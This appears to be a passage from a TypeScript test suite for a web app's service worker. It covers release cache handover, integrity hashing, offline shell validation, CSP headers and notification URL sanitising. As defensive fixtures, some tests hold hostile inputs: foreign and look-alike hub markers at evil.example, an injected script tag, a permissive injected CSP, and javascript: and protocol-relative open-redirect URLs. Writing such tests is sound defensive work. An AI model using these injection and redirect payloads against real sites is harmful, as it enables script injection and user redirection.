  await shared.put("/assets/app-1.js", new Response(APP, { headers: JS }));
  await shared.put("/assets/vendor-1.js", new Response(VENDOR, { headers: JS }));
  stores.set(CACHE, shared);

  const offline = worker({ ...RELEASE_B, stores });
  await assert.rejects(offline.install());
  assert.equal(stores.get(CACHE), shared);
  assert.deepEqual(
    (await shared.keys()).map((r) => new URL(r.url).pathname),
    ["/", "/assets/app-1.js", "/assets/vendor-1.js"],
    "the shared cache still opens the release before offline",
  );

  const online = worker({ ...RELEASE_B, stores, network: { "/sessions": [SHELL_B, HTML], "/assets/app-2.js": [APP_B, JS] } });
  await online.install();
  await online.activate();
  assert.deepEqual([...stores.keys()], [online.cacheName]);
  assert.equal(await (await online.cache()).text("/assets/vendor-1.js"), VENDOR, "carried from the shared cache");
  assert.equal(await (await online.cache()).match("/assets/app-1.js"), undefined, "not this build's");
});

test("an install whose cache is deleted under it (an earlier worker's activate) fails rather than take over without it", async () => {
  const stores = new Map<string, FakeCache>();
  const a = await releaseA(stores);
  const b = worker({
    ...RELEASE_B,
    stores,
    network: { "/sessions": [SHELL_B, HTML], "/assets/app-2.js": [APP_B, JS] },
    onFetch: (path) => void (path === "/assets/app-2.js" && stores.delete(b.cacheName)),
  });
  await assert.rejects(b.install(), /lost/);
  assert.equal(b.skipped, false);
  assert.equal(await (await a.navigate("/sessions"))!.text(), SHELL, "A is still in charge, and opens offline");
});

test("the kill switch: a worker with CACHE bumped takes nothing from any cache before it, the oldest name's included", async () => {
  const LAZY = "export const lazy = 1;";
  const stores = new Map<string, FakeCache>();
  await releaseA(stores);
  // Besides A's own: the cache every build shared before builds had their own, and the one before that name.
  for (const name of [CACHE, "rh-sw-v1"]) {
    const cache = new FakeCache();
    await cache.put("/assets/vendor-1.js", new Response(VENDOR, { headers: JS }));
    await cache.put("/assets/lazy-1.js", new Response(LAZY, { headers: JS }));
    stores.set(name, cache);
  }
  await stores.get(RELEASE_A_CACHE)!.put("/assets/lazy-1.js", new Response(LAZY, { headers: JS }));
  const bumped = SOURCE.replace(`const CACHE = "${CACHE}";`, 'const CACHE = "droppen-sw-v2";');
  assert.notEqual(bumped, SOURCE);
  const table = { ...RELEASE_B.table, "/assets/lazy-1.js": sha(LAZY) };
  const b = worker({ ...RELEASE_B, table, stores, source: bumped, network: { "/sessions": [SHELL_B, HTML], "/assets/app-2.js": [APP_B, JS] } });
  // Not on the network, and taken from none of the caches before it: the install fails.
  await assert.rejects(b.install());
  assert.ok(b.fetched.includes("/assets/vendor-1.js"), "the unchanged vendor chunk was asked of the network");
  b.network["/assets/vendor-1.js"] = [VENDOR, JS];
  await b.install();
  await b.activate();
  assert.equal(b.cacheName, "droppen-sw-v2-b");
  assert.deepEqual([...stores.keys()], [b.cacheName], "and every cache before it goes");
  assert.equal(await (await b.cache()).match("/assets/lazy-1.js"), undefined, "a lazy chunk is not carried from any of them");
});

/** A's cache's name (`releaseA`'s build). */
const RELEASE_A_CACHE = `${CACHE}-${RELEASE_A.build}`;

/** B installed (online), then the network gone: what the browser activates next. */
async function installedB(stores: Map<string, FakeCache>, extra: Partial<Parameters<typeof worker>[0]> = {}) {
  const b = worker({ ...RELEASE_B, stores, network: { "/sessions": [SHELL_B, HTML], "/assets/app-2.js": [APP_B, JS] }, ...extra });
  await b.install();
  const network = { ...b.network };
  for (const path of Object.keys(b.network)) delete b.network[path];
  return { b, online: () => Object.assign(b.network, network) };
}

test("a build whose cache lost its shell or a boot chunk after its install lets go of nothing until it has them again", async () => {
  const lose: [string, (stores: Map<string, FakeCache>, b: ReturnType<typeof worker>) => Promise<unknown>][] = [
    ["its whole cache", async (stores, b) => stores.delete(b.cacheName)],
    ["only its own entry chunk", async (_, b) => (await b.cache()).delete("/assets/app-2.js")],
    ["only its shell", async (_, b) => (await b.cache()).delete("/")],
  ];
  for (const [what, loss] of lose) {
    const stores = new Map<string, FakeCache>();
    const a = await releaseA(stores);
    const { b, online } = await installedB(stores);
    await loss(stores, b);
    // Taking over offline: nothing to make its cache whole with.
    await b.activate();
    assert.ok(stores.has(RELEASE_A_CACHE), `${what}: A's cache is kept`);
    assert.equal(await (await a.cache()).text("/"), SHELL, what);
    assert.equal(await (await a.cache()).text("/assets/app-1.js"), APP, what);
    // Back online, the next navigation makes it whole, and only then are the caches before it let go.
    online();
    await b.navigate("/sessions");
    assert.deepEqual([...stores.keys()], [b.cacheName], `${what}: whole again, A's cache goes`);
    for (const path of Object.keys(b.network)) delete b.network[path];
    assert.equal(await (await b.navigate("/sessions"))!.text(), SHELL_B, `${what}: B opens offline`);
    assert.equal(await (await b.get("/assets/app-2.js"))!.text(), APP_B, what);
  }
});

test("a shell written over the install's with another mode: the install fails, and activate wants that mode's boot set", async () => {
  const CLOUD = "export const cloud = 2;";
  const cloud = { precacheCloud: ["/assets/cloud-2.js"], table: { ...RELEASE_B.table, "/assets/cloud-2.js": sha(CLOUD) } };
  const markedB = SHELL_B.replace("<head>", '<head><meta name="droppen-hub" content="wss://droppen.test" />');
  // During the install: the local shell it fetched is replaced by this build's shell with a hub's marker.
  {
    const stores = new Map<string, FakeCache>();
    const a = await releaseA(stores);
    let b: ReturnType<typeof worker>;
    b = worker({
      ...RELEASE_B,
      ...cloud,
      stores,
      network: { "/sessions": [SHELL_B, HTML], "/assets/app-2.js": [APP_B, JS], "/assets/vendor-1.js": [VENDOR, JS] },
      onFetch: (path) => {
        if (path === "/assets/app-2.js") void b.cache().then((c) => c.put("/", new Response(markedB, { headers: HTML })));
      },
    });
    assert.equal(await update(a, b), a, "read back against the shell it fetched: not this install's");
    assert.equal(stores.has(b.cacheName), false, "and its cache is gone");
  }
  // After it, before activate: the marked shell wants the cloud chunk, which is not there and not to be had offline.
  {
    const stores = new Map<string, FakeCache>();
    await releaseA(stores);
    const { b, online } = await installedB(stores, cloud);
    await (await b.cache()).put("/", new Response(markedB, { headers: HTML }));
    await b.activate();
    assert.ok(stores.has(RELEASE_A_CACHE), "A's cache is kept");
    assert.equal(await (await b.cache()).text("/"), markedB, "the marked shell is this build's: kept, its cloud chunk wanted");
    online();
    b.network["/sessions"] = [markedB, HTML];
    b.network["/assets/cloud-2.js"] = [CLOUD, JS];
    await b.navigate("/sessions");
    assert.equal(await (await b.cache()).text("/assets/cloud-2.js"), CLOUD);
    assert.deepEqual([...stores.keys()], [b.cacheName]);
  }
});

test("an asset is kept only with a content type of its kind, from its own URL, and rebuilt without the response's other headers", async () => {
  const CSS = "body { color: red }";
  const table = { ...RELEASE_B.table, "/assets/app-2.css": sha(CSS) };
  const precache = [...RELEASE_B.precache, "/assets/app-2.css"];
  const network = { "/sessions": [SHELL_B, HTML], "/assets/vendor-1.js": [VENDOR, JS], "/assets/app-2.css": [CSS, { "content-type": "text/css" }] } as Record<string, Answer>;
  const wrong: [string, Answer][] = [
    ["a script as CSS", [APP_B, { "content-type": "text/css" }]],
    ["a script as plain text", [APP_B, { "content-type": "text/plain" }]],
    ["a script from a redirect", [APP_B, JS, { redirected: true, url: `${ORIGIN}/elsewhere/app-2.js` }]],
    ["a script from another URL", [APP_B, JS, { url: `${ORIGIN}/assets/app-2.js?v=2` }]],
    ["a partial answer", [APP_B, JS, { status: 206 }]],
  ];
  for (const [what, answer] of wrong) {
    const sw = worker({ ...RELEASE_B, table, precache, network: { ...network, "/assets/app-2.js": answer } });
    await assert.rejects(sw.install(), `${what}: the install fails`);
    assert.equal(sw.stores.size, 0, `${what}: and keeps nothing`);
  }
  const css = worker({ ...RELEASE_B, table, precache, network: { ...network, "/assets/app-2.js": [APP_B, JS], "/assets/app-2.css": [CSS, JS] } });
  await assert.rejects(css.install(), "a stylesheet as a script");

  // Bytes right, but kept with headers that would stop a request matching them or misdescribe the body.
  const sw = worker({
    ...RELEASE_B,
    table,
    precache,
    network: { ...network, "/assets/app-2.js": [APP_B, { ...JS, vary: "Accept", "content-encoding": "br", "content-length": "9999" }] },
  });
  const old = new FakeCache();
  await old.put("/assets/vendor-1.js", new Response(VENDOR, { headers: { ...JS, vary: "Accept" } }));
  sw.stores.set(CACHE, old);
  await sw.install();
  for (const path of ["/assets/app-2.js", "/assets/vendor-1.js", "/assets/app-2.css"]) {
    const kept = (await (await sw.cache()).match(path))!;
    assert.deepEqual([...kept.headers.keys()], ["content-type"], `${path}: its content type alone`);
  }
  assert.deepEqual(
    sw.fetched.filter((f) => f.startsWith("/assets/")),
    ["/assets/app-2.js", "/assets/app-2.css"],
    "the vendor chunk carried, rebuilt, not fetched",
  );
});

test("only a listed asset's own URL is carried or kept: never a query's variant or another origin's copy", async () => {
  const LAZY = "export const lazy = 1;";
  const table = { ...RELEASE_B.table, "/assets/lazy-1.js": sha(LAZY) };
  const stores = new Map<string, FakeCache>();
  const shared = new FakeCache();
  await shared.put(`${ORIGIN}/assets/lazy-1.js?v=1`, new Response(LAZY, { headers: JS }));
  await shared.put("https://elsewhere.example/assets/lazy-1.js", new Response(LAZY, { headers: JS }));
  await shared.put("/assets/vendor-1.js", new Response(VENDOR, { headers: JS }));
  stores.set(CACHE, shared);
  const b = worker({ ...RELEASE_B, table, stores, network: { "/sessions": [SHELL_B, HTML], "/assets/app-2.js": [APP_B, JS] } });
  await b.install();
  await b.activate();
  assert.deepEqual(await (await b.cache()).paths(), ["/", COMPLETE, "/assets/app-2.js", "/assets/vendor-1.js"].sort());
  // A page asking with a query: the network's answer, never kept.
  b.network["/assets/lazy-1.js"] = [LAZY, JS];
  assert.equal(await (await b.get("/assets/lazy-1.js?v=2"))!.text(), LAZY);
  assert.equal(await (await b.cache()).match("/assets/lazy-1.js?v=2"), undefined);
  assert.equal(await (await b.cache()).match("/assets/lazy-1.js"), undefined);
  // Its own URL: kept.
  assert.equal(await (await b.get("/assets/lazy-1.js"))!.text(), LAZY);
  assert.equal(await (await b.cache()).text("/assets/lazy-1.js"), LAZY);
});

test("a failed install gives its room back, as does one that died part way: the next release still fits", async () => {
  const pad = (s: string) => s.padEnd(1000, " ");
  const app = (n: number) => pad(`console.log('release ${n}')`);
  const big = (n: number) => pad(`export const big${n} = 1;`);
  const shell = (n: number) => SHELL.replace("app-1", `app-${n}`);
  const release = (n: number) => ({
    build: `r${n}`,
    shell: sha(shell(n)),
    precache: [`/assets/app-${n}.js`, `/assets/big-${n}.js`],
    table: { [`/assets/app-${n}.js`]: sha(app(n)), [`/assets/big-${n}.js`]: sha(big(n)) },
  });
  const online = (n: number) => ({ "/sessions": [shell(n), HTML], [`/assets/app-${n}.js`]: [app(n), JS], [`/assets/big-${n}.js`]: [big(n), JS] }) as Record<string, Answer>;
  // Room for two releases, not three.
  const stores = new Storage(5000);
  const a = worker({ ...release(1), stores, network: online(1) });
  await a.install();
  await a.activate();
  for (const path of Object.keys(a.network)) delete a.network[path];

  // B: cut off after its app chunk, before its big one.
  const b = worker({ ...release(2), stores, network: { ...online(2), "/assets/big-2.js": 404 } });
  assert.equal(await update(a, b), a);
  assert.equal(stores.has(b.cacheName), false, "B's room is given back");

  // B': as if the browser had closed part way: what it put there, and no mark that it finished.
  const dead = new FakeCache(stores);
  await dead.put("/", new Response(shell(2), { headers: HTML }));
  await dead.put("/assets/app-2.js", new Response(app(2), { headers: JS }));
  stores.set(`${CACHE}-r2`, dead);

  // C, fully online: it fits, and takes over.
  const c = worker({ ...release(3), stores, network: online(3) });
  assert.equal(await update(a, c), c);
  assert.deepEqual([...stores.keys()], [c.cacheName]);
  for (const path of Object.keys(c.network)) delete c.network[path];
  assert.equal(await (await c.navigate("/sessions"))!.text(), shell(3));

  // And while C was failing for want of room, A was untouched.
  const full = new Storage(3000);
  const a2 = worker({ ...release(1), stores: full, network: online(1) });
  await a2.install();
  await a2.activate();
  for (const path of Object.keys(a2.network)) delete a2.network[path];
  const c2 = worker({ ...release(3), stores: full, network: online(3) });
  assert.equal(await update(a2, c2), a2, "no room for C next to A");
  assert.equal(await (await a2.navigate("/sessions"))!.text(), shell(1));
  assert.deepEqual([...full.keys()], [a2.cacheName]);
});

test("the offline shell: kept and served only when it is this build's, this origin's hub's marker aside", async () => {
  // Online: served as it came, and kept only if it is this build's.
  const sw = worker({ network: { "/sessions": [marked(), HTML] } });
  assert.equal(await (await sw.navigate("/sessions"))!.text(), marked());
  assert.equal(await (await sw.cache()).text("/"), marked(), "with the marker: kept");
  delete sw.network["/sessions"];
  assert.equal(await (await sw.navigate("/sessions"))!.text(), marked(), "offline: the kept shell");

  // Another build's shell (a newer release while this worker is the older one): served online, never kept.
  const newer = worker({ network: { "/signin": [SHELL.replace("app-1", "app-2"), HTML] } });
  assert.match(await (await newer.navigate("/signin"))!.text(), /app-2/);
  assert.equal(await (await newer.cache()).match("/"), undefined);

  // A marker that is not exactly the hub's, or not where it writes it, is part of the shell.
  for (const odd of [SHELL.replace("<head>", '<head><meta name="droppen-hub" content="javascript:x" />'), SHELL.replace("</head>", '<meta name="droppen-hub" content="wss://x" /></head>')]) {
    const sw2 = worker({ network: { "/": [odd, HTML] } });
    await sw2.navigate("/");
    assert.equal(await (await sw2.cache()).match("/"), undefined, odd);
  }

  // A tampered shell in the cache is not served offline, and goes.
  const offline = worker();
  await (await offline.cache()).put("/", new Response(SHELL.replace("</body>", "<script>evil()</script></body>"), { headers: HTML }));
  await assert.rejects(offline.navigate("/sessions"));
  assert.equal(await (await offline.cache()).match("/"), undefined);
});

test("the old marker's name is read for one release: the shell is still this build's", async () => {
  const sw = worker({ network: { "/sessions": [legacyMarked(), HTML] } });
  assert.equal(await (await sw.navigate("/sessions"))!.text(), legacyMarked());
  assert.equal(await (await sw.cache()).text("/"), legacyMarked(), "kept as this build's with the old marker");
});

test("a shell pointed at any hub but this origin's own is never kept, served or left in the cache", async () => {
  const own = '<meta name="droppen-hub" content="wss://droppen.test" />';
  const foreign = [
    ["another hub", marked("wss://evil.example")],
    ["ws:// on an https origin", marked("ws://droppen.test")],
    ["another port", marked("wss://droppen.test:8443")],
    ["a second marker", SHELL.replace("<head>", `<head>${own}<meta name="droppen-hub" content="wss://evil.example" />`)],
    ["the marker twice", SHELL.replace("<head>", `<head>${own}${own}`)],
    ["the marker elsewhere", SHELL.replace("</head>", `${own}</head>`)],
  ];
  for (const [what, shell] of foreign) {
    // Online: served as it came (the page is the network's), never kept.
    const sw = worker({ network: { "/sessions": [shell, HTML] } });
    assert.equal(await (await sw.navigate("/sessions"))!.text(), shell, what);
    assert.equal(await (await sw.cache()).match("/"), undefined, `${what}: not kept`);
    // Written into the cache by a page: not served offline, and gone.
    const offline = worker();
    await (await offline.cache()).put("/", new Response(shell, { headers: HTML }));
    await assert.rejects(offline.navigate("/sessions"), `${what}: not served`);
    assert.equal(await (await offline.cache()).match("/"), undefined, `${what}: dropped`);
    // And on activate.
    const later = worker();
    await (await later.cache()).put("/", new Response(shell, { headers: HTML }));
    await later.activate();
    assert.equal(await (await later.cache()).match("/"), undefined, `${what}: dropped on activate`);
  }
});

test("every build keeps a shell marked with this origin's own hub or droppen.app's canonical one, and no other", async () => {
  const api = "wss://api.droppen.app";
  assert.match(SOURCE, /^const CANONICAL_HUB = "wss:\/\/api\.droppen\.app";$/m, "named by the worker's own source");
  // The worker as every droppen.app build ships it: no hub filled in.
  for (const [what, shell] of [
    ["the canonical hub (a cloud build's shell, my. and www.)", marked(api)],
    ["the canonical hub, by the old marker's name", legacyMarked(api)],
    ["this origin's own hub", marked()],
  ]) {
    const sw = worker({ network: { "/sessions": [shell, HTML] } });
    assert.equal(await (await sw.navigate("/sessions"))!.text(), shell, what);
    assert.equal(await (await sw.cache()).text("/"), shell, `${what}: kept`);
    delete sw.network["/sessions"];
    assert.equal(await (await sw.navigate("/sessions"))!.text(), shell, `${what}: served offline`);
    // And kept through activate, where every cached shell is checked again.
    const later = worker();
    await (await later.cache()).put("/", new Response(shell, { headers: HTML }));
    await later.activate();
    assert.equal(await (await later.cache()).text("/"), shell, `${what}: kept on activate`);
  }
  for (const [what, shell] of [
    ["another hub", marked("wss://evil.example")],
    ["the canonical hub over ws://", marked("ws://api.droppen.app")],
    ["a look-alike of the canonical hub", marked("wss://api.droppen.app.evil.example")],
    ["the canonical hub and this origin's", SHELL.replace("<head>", `<head><meta name="droppen-hub" content="${api}" /><meta name="droppen-hub" content="wss://droppen.test" />`)],
  ]) {
    const sw = worker({ network: { "/sessions": [shell, HTML] } });
    await sw.navigate("/sessions");
    assert.equal(await (await sw.cache()).match("/"), undefined, `${what}: not kept`);
    const offline = worker();
    await (await offline.cache()).put("/", new Response(shell, { headers: HTML }));
    await assert.rejects(offline.navigate("/sessions"), `${what}: not served`);
    assert.equal(await (await offline.cache()).match("/"), undefined, `${what}: dropped`);
  }
});

test("a cloud build for another hub (`DROPPEN_WEB_HUB_ORIGIN`) keeps that hub's shell too, and still no other", async () => {
  const other = "wss://hub.example";
  for (const origin of [other, "wss://api.droppen.app", "wss://droppen.test"]) {
    const sw = worker({ hub: other, network: { "/sessions": [marked(origin), HTML] } });
    await sw.navigate("/sessions");
    assert.equal(await (await sw.cache()).text("/"), marked(origin), `${origin}: kept`);
  }
  const foreign = worker({ hub: other, network: { "/sessions": [marked("wss://evil.example"), HTML] } });
  await foreign.navigate("/sessions");
  assert.equal(await (await foreign.cache()).match("/"), undefined);
  // Without it, that hub is another hub like any.
  const plain = worker({ network: { "/sessions": [marked(other), HTML] } });
  await plain.navigate("/sessions");
  assert.equal(await (await plain.cache()).match("/"), undefined);
});

test("the offline shell is served with the worker's own headers, never the cached ones", async () => {
  const scripts = ["'sha256-boot'"];
  const sw = worker({ scripts });
  // A page wrote this build's shell with a permissive policy of its own.
  await (await sw.cache()).put(
    "/",
    new Response(marked(), { headers: { "content-type": "text/html", "content-security-policy": "script-src * 'unsafe-inline'", "x-from-the-page": "1" } }),
  );
  const res = (await sw.navigate("/sessions"))!;
  assert.equal(await res.text(), marked());
  assert.equal(res.headers.get("x-from-the-page"), null);
  assert.equal(res.headers.get("content-type"), "text/html; charset=utf-8");
  assert.equal(res.headers.get("x-content-type-options"), "nosniff");
  assert.equal(res.headers.get("referrer-policy"), "no-referrer");
  assert.equal(res.headers.get("permissions-policy"), "publickey-credentials-get=(self), publickey-credentials-create=(self)");
  assert.equal(
    res.headers.get("content-security-policy"),
    "default-src 'self'; script-src 'self' 'sha256-boot'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self' data:; " +
      "connect-src 'self' wss://droppen.test https: wss:; worker-src 'self' blob:; manifest-src 'self'; frame-src 'self'; frame-ancestors 'none'; " +
      "base-uri 'self'; form-action 'self'; object-src 'none'",
  );
  // A local server's shell (no marker): the same policy on its own origin, framed by itself as that server allows.
  const local = worker({ scripts });
  await (await local.cache()).put("/", new Response(SHELL, { headers: { "content-security-policy": "frame-ancestors *" } }));
  const policy = (await local.navigate("/sessions"))!.headers.get("content-security-policy")!;
  assert.match(policy, /script-src 'self' 'sha256-boot';/);
  assert.match(policy, /connect-src 'self' wss:\/\/droppen\.test;/);
  assert.match(policy, /frame-ancestors 'self'/);
});

test("a tapped notification leads only to a path of this origin, focused or opened", async () => {
  const cases: [unknown, string][] = [
    ["/sessions/claude/abc?x=1#end", "/sessions/claude/abc?x=1#end"],
    ["https://evil.example/x", "/sessions"],
    ["//evil.example/x", "/sessions"],
    ["/\\evil.example/x", "/sessions"],
    ["/\t/evil.example/x", "/sessions"],
    ["javascript:alert(1)", "/sessions"],
    [42, "/sessions"],
    [undefined, "/sessions"],
  ];
  for (const [url, to] of cases) {
    const sw = worker();
    await sw.tap(url);
    assert.deepEqual(sw.opened, [to], `openWindow for ${String(url)}`);
    const open = worker();
    open.windows.push({ focus: async () => undefined, postMessage: (m) => void open.posted.push(m) });
    await open.tap(url);
    assert.deepEqual(open.posted, [{ type: "nav", url: to }], `postMessage for ${String(url)}`);
    assert.deepEqual(open.opened, []);
  }
});

test("the build writes every asset's sha256 and the shell's into sw.js, sorted, and fails without the markers", () => {
  const dir = mkdtempSync(join(tmpdir(), "sw-integrity-"));
  try {
    mkdirSync(join(dir, "assets", "fonts"), { recursive: true });
    writeFileSync(join(dir, "index.html"), BUILT);
    writeFileSync(join(dir, "assets", "vendor-1.js"), VENDOR);
    writeFileSync(join(dir, "assets", "app-1.js"), APP);
    writeFileSync(join(dir, "assets", "fonts", "a.woff2"), "font$&$'");
    writeFileSync(join(dir, "sw.js"), SOURCE);
    fillServiceWorker(dir, ["/assets/app-1.js"], { cloudBoot: ["/assets/vendor-1.js"] });
    let text = readFileSync(join(dir, "sw.js"), "utf8");
    assert.match(text, /^const HUB_ORIGIN = "";$/m, "a normal build: only this origin's own marker is accepted");
    assert.match(text, /^const PRECACHE = \["\/assets\/app-1\.js"\];$/m);
    assert.match(text, /^const PRECACHE_CLOUD = \["\/assets\/vendor-1\.js"\];$/m);
    const table = JSON.parse(/^const INTEGRITY = (\{.*\});$/m.exec(text)![1]!);
    assert.deepEqual(Object.keys(table), ["/assets/app-1.js", "/assets/fonts/a.woff2", "/assets/vendor-1.js"]);
    assert.equal(table["/assets/fonts/a.woff2"], sha("font$&$'"));
    assert.match(text, new RegExp(`^const SHELL_SHA256 = "${sha(BUILT)}";$`, "m"));
    // The inline boot script's CSP source, as a hub allows it; the module script (src=) is none.
    const sources = JSON.parse(/^const SHELL_SCRIPTS = (\[.*\]);$/m.exec(text)![1]!);
    assert.deepEqual(sources, [`'sha256-${createHash("sha256").update(BOOT).digest("base64")}'`]);
    assert.deepEqual(inlineScriptSources(BUILT), sources);
    assert.match(text, /^const LANGUAGES = \{\};$/m, "no language chunks given: none");
    // Last, the build's id: the worker's own sha256 with everything else filled in.
    const build = /^const BUILD = "([0-9a-f]{16})";$/m.exec(text)![1]!;
    assert.equal(build, sha(text.replace(`const BUILD = "${build}";`, 'const BUILD = "";')).slice(0, 16));
    // Filled once: a second run finds no marker.
    assert.throws(() => fillServiceWorker(dir, []), /has no `const PRECACHE = \[\];` to fill in/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("the build writes each language's translations into the worker, for it to precache the ones the browser shows", () => {
  const dir = mkdtempSync(join(tmpdir(), "sw-integrity-"));
  try {
    mkdirSync(join(dir, "assets"), { recursive: true });
    writeFileSync(join(dir, "index.html"), BUILT);
    writeFileSync(join(dir, "sw.js"), SOURCE);
    const languages = { ja: { prefix: "/assets/lang-ja-", files: ["/assets/lang-ja-2.js"] } };
    fillServiceWorker(dir, [], { languages });
    assert.deepEqual(JSON.parse(/^const LANGUAGES = (\{.*\});$/m.exec(readFileSync(join(dir, "sw.js"), "utf8"))![1]!), languages);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

/** `fillServiceWorker` run on a fresh build with `opts`: the `sw.js` it writes. */
function filled(opts: Parameters<typeof fillServiceWorker>[2], source = SOURCE): string {
  const dir = mkdtempSync(join(tmpdir(), "sw-integrity-"));
  try {
    mkdirSync(join(dir, "assets"), { recursive: true });
    writeFileSync(join(dir, "index.html"), BUILT);
    writeFileSync(join(dir, "assets", "app-1.js"), APP);
    writeFileSync(join(dir, "sw.js"), source);
    fillServiceWorker(dir, ["/assets/app-1.js"], opts);
    return readFileSync(join(dir, "sw.js"), "utf8");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

test("a cloud build for droppen.app's canonical hub writes the plain build's worker, byte for byte", () => {
  assert.equal(CANONICAL_HUB, "wss://api.droppen.app");
  assert.equal(CANONICAL_HUB, VERIFIER_CANONICAL_HUB, "the hub scripts/verify-web.mjs accepts for droppen.app's hosts");
  assert.equal(cloudConfig({ DROPPEN_WEB_MODE: "cloud" })?.hubOrigin, CANONICAL_HUB, "the cloud build's default marker");
  const plain = filled({});
  assert.equal(filled({ hubOrigin: CANONICAL_HUB }), plain);
  assert.match(plain, /^const HUB_ORIGIN = "";$/m);
});

test("a cloud build for another hub writes it into the worker, which accepts it too", () => {
  assert.match(filled({ hubOrigin: "wss://hub.example" }), /^const HUB_ORIGIN = "wss:\/\/hub\.example";$/m);
  assert.notEqual(filled({ hubOrigin: "wss://hub.example" }), filled({}), "that build's worker is not the attested one");
});

test("the build refuses a worker that does not name droppen.app's canonical hub as the build does", () => {
  for (const source of [SOURCE.replace(/^const CANONICAL_HUB = .*$/m, ""), SOURCE.replace('const CANONICAL_HUB = "wss://api.droppen.app";', 'const CANONICAL_HUB = "wss://hub.example";')]) {
    assert.throws(() => filled({}, source), /has no `const CANONICAL_HUB = "wss:\/\/api\.droppen\.app";`/);
  }
});
